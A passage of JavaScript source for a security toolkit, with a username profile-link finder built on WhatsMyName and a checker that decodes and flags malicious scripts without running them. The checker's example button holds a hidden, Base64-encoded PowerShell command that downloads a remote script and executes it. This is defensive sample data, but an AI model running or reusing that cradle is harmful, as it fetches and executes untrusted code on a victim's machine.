        if (!sites) return out.innerHTML = u.card("Username", '<p class="muted">The site list (WhatsMyName on GitHub) did not load. Try again in a minute.</p>');
        var all = profileLinks(sites, v), cats = {}; all.forEach(function (l) { cats[l.cat] = (cats[l.cat] || 0) + 1; });
        var adult = Object.keys(cats).filter(function (c) { return /nsfw/i.test(c); });
        var catNames = Object.keys(cats).filter(function (c) { return adult.indexOf(c) < 0; }).sort();
        out.innerHTML = '<div class="card mt"><header><h2 id="un-h"></h2><span class="muted">list: WhatsMyName</span></header>' +
          '<div class="filters"><input id="un-q" placeholder="Filter by site name" aria-label="Filter by site name" style="flex:1"><select id="un-c" aria-label="Category"><option value="">All categories</option>' + catNames.map(function (c) { return "<option>" + esc(c) + "</option>"; }).join("") + "</select>" +
          (adult.length ? '<label class="muted" style="display:flex;gap:6px;align-items:center"><input type="checkbox" id="un-a"> include adult sites</label>' : "") + "</div>" +
          '<div style="display:flex;gap:10px;margin:10px 0"><button class="btn" id="un-copy" type="button">Copy links</button><button class="btn" id="un-dl" type="button">Download list</button></div><div id="un-list"></div>' +
          '<p class="muted" style="margin-top:10px">Links open the real profile page of each site in a new tab, and only when you click. A page that loads may still say the user does not exist. Site list by <a href="https://github.com/WebBreacher/WhatsMyName" target="_blank" rel="noopener noreferrer">WhatsMyName</a>, licensed CC BY-SA 4.0.</p></div>';
        var cur = [];
        function draw() {
          var q = out.querySelector("#un-q").value.toLowerCase().trim(), c = out.querySelector("#un-c").value, a = out.querySelector("#un-a") && out.querySelector("#un-a").checked;
          cur = all.filter(function (l) { return (!q || l.name.toLowerCase().indexOf(q) >= 0) && (!c || l.cat === c) && (a || adult.indexOf(l.cat) < 0); });
          out.querySelector("#un-h").textContent = cur.length + " profile links for " + v;
          out.querySelector("#un-list").innerHTML = cur.slice(0, 400).map(function (l) { return '<div class="rule"><b>' + esc(l.name) + '</b><span class="muted">' + esc(l.cat) + '</span><a class="btn" href="' + esc(window.safeUrl(l.url)) + '" target="_blank" rel="noopener noreferrer">Open</a></div>'; }).join("") + (cur.length > 400 ? '<p class="muted">Showing 400. Narrow the filter to see others.</p>' : "");
        }
        out.oninput = draw; out.onchange = draw;
        out.querySelector("#un-copy").onclick = function () { var b = this, t = cur.map(function (l) { return l.name + ": " + l.url; }).join("\n"); (navigator.clipboard && navigator.clipboard.writeText ? navigator.clipboard.writeText(t) : Promise.reject()).then(function () { b.textContent = "Copied"; setTimeout(function () { b.textContent = "Copy links"; }, 1300); }, function () { prompt("Copy", t); }); };
        out.querySelector("#un-dl").onclick = function () { u.download(v + "-profile-links.txt", cur.map(function (l) { return l.name + ": " + l.url; }).join("\n")); };
        draw();
      });
    });
  };

  T.payload = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("pl", "Script, command, request or encoded text", "Paste a PowerShell or shell command, a web request, a macro, a script or an encoded blob", '<button class="btn pri" data-go type="button">Check payload</button><button class="btn" data-eg type="button">Try an example</button>', "Looks for known malicious patterns, and peels Base64, PowerShell -enc, URL, hex and charcode encodings first. It never runs anything and sends nothing anywhere. A clean result does not mean the content is safe.");
    var ta = body.querySelector("#pl"), SEV = { high: "critical", medium: "high", low: "medium" };
    function run() {
      var r = KPayload.analyze(ta.value);
      var tone = /Very likely|Likely/.test(r.verdict) ? "critical" : r.verdict === "Suspicious" ? "high" : r.verdict === "Minor signs" ? "medium" : "low";
      var head = '<div class="det"><div class="big"><span class="sev ' + tone + '">' + esc(r.verdict) + '</span></div><div><b>' + r.findings.length + " sign" + (r.findings.length === 1 ? "" : "s") + ' found</b><div class="muted">' + esc(r.note) + "</div></div></div>";
      var list = r.findings.map(function (f) { return '<div class="rule"><span class="sev ' + SEV[f.sev] + '">' + esc(f.sev) + "</span><b>" + esc(f.title) + '</b><small><a href="#/hunts/' + esc(f.tech) + '">' + esc(f.tech) + "</a>" + (f.layer ? ", found after decoding layer " + f.layer : "") + '</small><div class="muted" style="flex-basis:100%">' + esc(f.why) + ' <code>' + esc(f.snippet) + "</code></div></div>"; }).join("");
      var ind = r.indicators, il = ind.ips.map(function (x) { return '<a class="pill" href="#/lookup/' + encodeURIComponent(x) + '">' + esc(x) + "</a>"; }).concat(ind.domains.map(function (x) { return '<a class="pill" href="#/lookup/' + encodeURIComponent(x) + '">' + esc(x) + "</a>"; })).join(" ");
      var lay = r.layers.length > 1 ? "<details><summary>Decoded layers (" + (r.layers.length - 1) + ")</summary>" + r.layers.slice(1).map(function (l) { return '<p class="muted">Layer ' + l.n + '</p><pre class="code"><code class="pl-l"></code></pre>'; }).join("") + "</details>" : "";
      out.innerHTML = u.card("Result", head + (list || "") + (il ? '<h4 style="margin:14px 0 6px">Addresses inside it</h4><div class="tags">' + il + "</div>" : "") + lay);
      [].forEach.call(out.querySelectorAll(".pl-l"), function (el, i) { el.textContent = r.layers[i + 1].t.slice(0, 4000); });
    }
    body.querySelector("[data-go]").onclick = run;
    body.querySelector("[data-eg]").onclick = function () { ta.value = "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA5AC8AYQAuAHAAcwAxACcAKQA="; run(); };
    if (pre) { ta.value = pre; run(); }
  };
  G.Osint3 = { tools: T, parseExif: parseExif, profileLinks: profileLinks, findRules: findRules };
})();
